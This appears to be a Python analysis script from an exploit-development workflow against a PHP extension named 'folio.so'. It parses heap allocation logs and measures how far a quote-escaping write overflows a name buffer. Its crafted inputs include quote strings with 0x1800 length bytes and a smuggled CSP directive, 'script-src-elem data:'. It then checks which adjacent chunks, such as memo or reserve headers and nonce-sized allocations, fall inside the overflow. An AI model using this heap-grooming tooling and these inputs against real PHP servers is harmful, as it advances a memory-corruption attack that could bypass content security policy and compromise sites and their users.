#!/usr/bin/env python3
from __future__ import annotations

import json
import re
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "73_preload_adjacency_analyzer.json"
TEXT_OUT = ROOT / "73_preload_adjacency_analyzer.out"


LINE_RE = re.compile(
    r"seq=(?P<seq>\d+) pid=(?P<pid>\d+) func=(?P<func>\S+) a=(?P<a>\d+) ret=(?P<ret>\S+) "
    r"p1=(?P<p1>\S+) p2=(?P<p2>\S+) caller=(?P<caller>\S+) file=(?P<file>\S+) sym=(?P<sym>\S+)"
)


def raw_carry_name() -> bytes:
    return b"''''" + (0x1800).to_bytes(2, "little")


def case_names() -> dict[str, bytes]:
    directive = b"A; script-src-elem data:; x"
    return {
        "normal_small": b"normal-name",
        "known_raw_overread": raw_carry_name(),
        "known_raw_overread_directive": raw_carry_name(),
        "q04_len17ff_disconnect": b"''''" + (0x17FF).to_bytes(2, "little"),
        "q06_len1800_disconnect": b"''''''" + (0x1800).to_bytes(2, "little"),
        "q04_directive_tail": b"''''" + directive,
    }


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        if b == ord("&"):
            total += 5
        elif b == ord("<"):
            total += 4
        elif b == ord(">"):
            total += 4
        elif b == ord('"'):
            total += 6
        elif b == ord("'"):
            total += 6
        else:
            total += 1
    return total


def ptr_int(s: str) -> int | None:
    if not s or s == "(nil)":
        return None
    if not s.startswith("0x"):
        return None
    return int(s, 16)


def parse_log(path: Path) -> list[dict]:
    events = []
    for line in path.read_text(errors="replace").splitlines():
        m = LINE_RE.search(line)
        if not m:
            continue
        d = m.groupdict()
        d["seq"] = int(d["seq"])
        d["a"] = int(d["a"])
        d["ret_int"] = ptr_int(d["ret"])
        events.append(d)
    return events


def classify_allocs(events: list[dict], name_ptr: int, first_folio_seq: int, last_folio_seq: int, write_end_delta: int) -> dict:
    pre = []
    post = []
    for e in events:
        if e["func"] != "_emalloc" or e["ret_int"] is None:
            continue
        delta = e["ret_int"] - name_ptr
        item = {
            "seq": e["seq"],
            "size": e["a"],
            "delta_from_name": delta,
            "file": e["file"],
            "sym": e["sym"],
            "ret": e["ret"],
            "in_forward_write_span": 0 <= delta <= write_end_delta,
            "behind_name": delta < 0,
        }
        if e["seq"] < first_folio_seq:
            pre.append(item)
        elif e["seq"] > last_folio_seq:
            post.append(item)
    nonce_sized_pre = [e for e in pre if 48 <= e["size"] <= 80]
    headerish_post = [e for e in post if e["size"] in {25, 29, 32, 39, 48, 56, 64, 72, 80, 275, 280, 282, 283, 284, 304}]
    return {
        "nearest_pre_allocs": sorted(pre, key=lambda x: abs(x["delta_from_name"]))[:12],
        "nonce_sized_pre_allocs": sorted(nonce_sized_pre, key=lambda x: abs(x["delta_from_name"]))[:12],
        "headerish_post_allocs": headerish_post[:20],
        "pre_allocs_in_forward_span": [e for e in pre if e["in_forward_write_span"]],
        "post_allocs_in_forward_span": [e for e in post if e["in_forward_write_span"]],
    }


def analyze_case(label: str, name: bytes) -> dict:
    log_path = WORK / f"72_alloc_{label}.log"
    events = parse_log(log_path)
    folio = [e for e in events if e["file"] == "folio.so" and e["func"] == "_emalloc"]
    if len(folio) < 3:
        return {"label": label, "error": "missing folio allocations", "event_count": len(events)}
    name_alloc, memo_alloc, reserve_alloc = folio[:3]
    name_ptr = name_alloc["ret_int"]
    if name_ptr is None:
        return {"label": label, "error": "missing name pointer", "event_count": len(events)}
    esc_len = escaped_len(name)
    # folio writes a zend_string header and then the escaped payload plus NUL.
    # The value starts at zend_string+0x18 on PHP 8.x; this matches the observed
    # adjacent chunk hit for the known q4/0x1800 primitive.
    write_end_delta = 0x18 + esc_len + 1
    alloc_size = name_alloc["a"]
    overflow_bytes = max(0, write_end_delta - alloc_size)
    memo_delta = memo_alloc["ret_int"] - name_ptr if memo_alloc["ret_int"] is not None else None
    reserve_delta = reserve_alloc["ret_int"] - name_ptr if reserve_alloc["ret_int"] is not None else None
    classes = classify_allocs(events, name_ptr, folio[0]["seq"], folio[-1]["seq"], write_end_delta)
    return {
        "label": label,
        "event_count": len(events),
        "name_hex": name.hex(),
        "raw_name_len": len(name),
        "escaped_name_len": esc_len,
        "name_alloc_size": alloc_size,
        "write_end_delta": write_end_delta,
        "estimated_overflow_bytes": overflow_bytes,
        "folio_allocs": [
            {"role": "name", "seq": name_alloc["seq"], "size": name_alloc["a"], "ret": name_alloc["ret"], "delta_from_name": 0},
            {"role": "memo", "seq": memo_alloc["seq"], "size": memo_alloc["a"], "ret": memo_alloc["ret"], "delta_from_name": memo_delta},
            {"role": "reserve", "seq": reserve_alloc["seq"], "size": reserve_alloc["a"], "ret": reserve_alloc["ret"], "delta_from_name": reserve_delta},
        ],
        "memo_header_in_write_span": memo_delta is not None and 0 <= memo_delta <= write_end_delta,
        "reserve_header_in_write_span": reserve_delta is not None and 0 <= reserve_delta <= write_end_delta,
        **classes,
    }


def main() -> int:
    analyses = [analyze_case(label, name) for label, name in case_names().items()]
    summary = {
        "case_count": len(analyses),
        "analyses": analyses,
        "reachable_nonce_sized_pre_allocs": [
            {
                "label": a["label"],
                "alloc": alloc,
            }
            for a in analyses
            if "nonce_sized_pre_allocs" in a
            for alloc in a["nonce_sized_pre_allocs"]
            if alloc["in_forward_write_span"]
        ],
        "cases_with_memo_hit": [a["label"] for a in analyses if a.get("memo_header_in_write_span")],
        "cases_with_reserve_hit": [a["label"] for a in analyses if a.get("reserve_header_in_write_span")],
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# preload adjacency analyzer",
        f"case_count={summary['case_count']} cases_with_memo_hit={summary['cases_with_memo_hit']} "
        f"cases_with_reserve_hit={summary['cases_with_reserve_hit']} "
        f"reachable_nonce_sized_pre_allocs={len(summary['reachable_nonce_sized_pre_allocs'])}",
    ]
    for a in analyses:
        if "error" in a:
            lines.append(f"{a['label']}: error={a['error']} events={a['event_count']}")
            continue
        nearest_nonce = a["nonce_sized_pre_allocs"][:3]
        lines.append(
            f"{a['label']}: raw={a['raw_name_len']} esc={a['escaped_name_len']} "
            f"name_alloc={a['name_alloc_size']} write_end_delta={a['write_end_delta']} "
            f"overflow={a['estimated_overflow_bytes']} "
            f"memo_delta={a['folio_allocs'][1]['delta_from_name']} memo_hit={a['memo_header_in_write_span']} "
            f"reserve_delta={a['folio_allocs'][2]['delta_from_name']} reserve_hit={a['reserve_header_in_write_span']} "
            f"nearest_nonce_sized_pre={nearest_nonce}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
